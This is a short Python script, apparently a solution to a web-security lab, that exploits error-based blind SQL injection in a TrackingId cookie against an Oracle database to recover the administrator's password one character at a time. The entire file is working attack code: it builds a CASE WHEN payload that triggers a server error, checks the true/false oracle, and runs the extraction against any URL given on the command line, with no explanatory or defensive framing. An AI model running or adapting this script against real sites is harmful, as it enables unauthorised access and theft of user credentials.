#!/usr/bin/env python3
import argparse
import sys

from lib import blind
from lib.client import Target
from lib.dialects import ORACLE

DIALECT = ORACLE
EXPR = "SELECT password FROM users WHERE username='administrator'"


def build_ask(target: Target, tracking_id: str) -> blind.Ask:
    def ask(condition: str) -> bool:
        payload = (
            f"{tracking_id}' AND (SELECT CASE WHEN ({condition}) "
            f"THEN {DIALECT.error_expr} ELSE 'a' END{DIALECT.from_dual})='a'{DIALECT.comment}"
        )
        resp = target.get("/", inject={"TrackingId": payload})
        return resp.status_code == 500
    return ask


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--tracking-id")
    ap.add_argument("--session")
    args = ap.parse_args()

    with Target.from_url(args.url, session=args.session) as target:
        tracking_id = args.tracking_id or target.grab_cookie("TrackingId")
        if not tracking_id:
            sys.exit("no TrackingId from server; pass --tracking-id")
        ask = build_ask(target, tracking_id)
        assert ask("1=1") and not ask("1=2"), "database not wired correctly"
        value = blind.extract_string(
            ask, EXPR, DIALECT, on_char=lambda i, c: print(f"[{i:2}] {c!r}")
        )
        print("\nrecovered:", value)


if __name__ == "__main__":
    main()
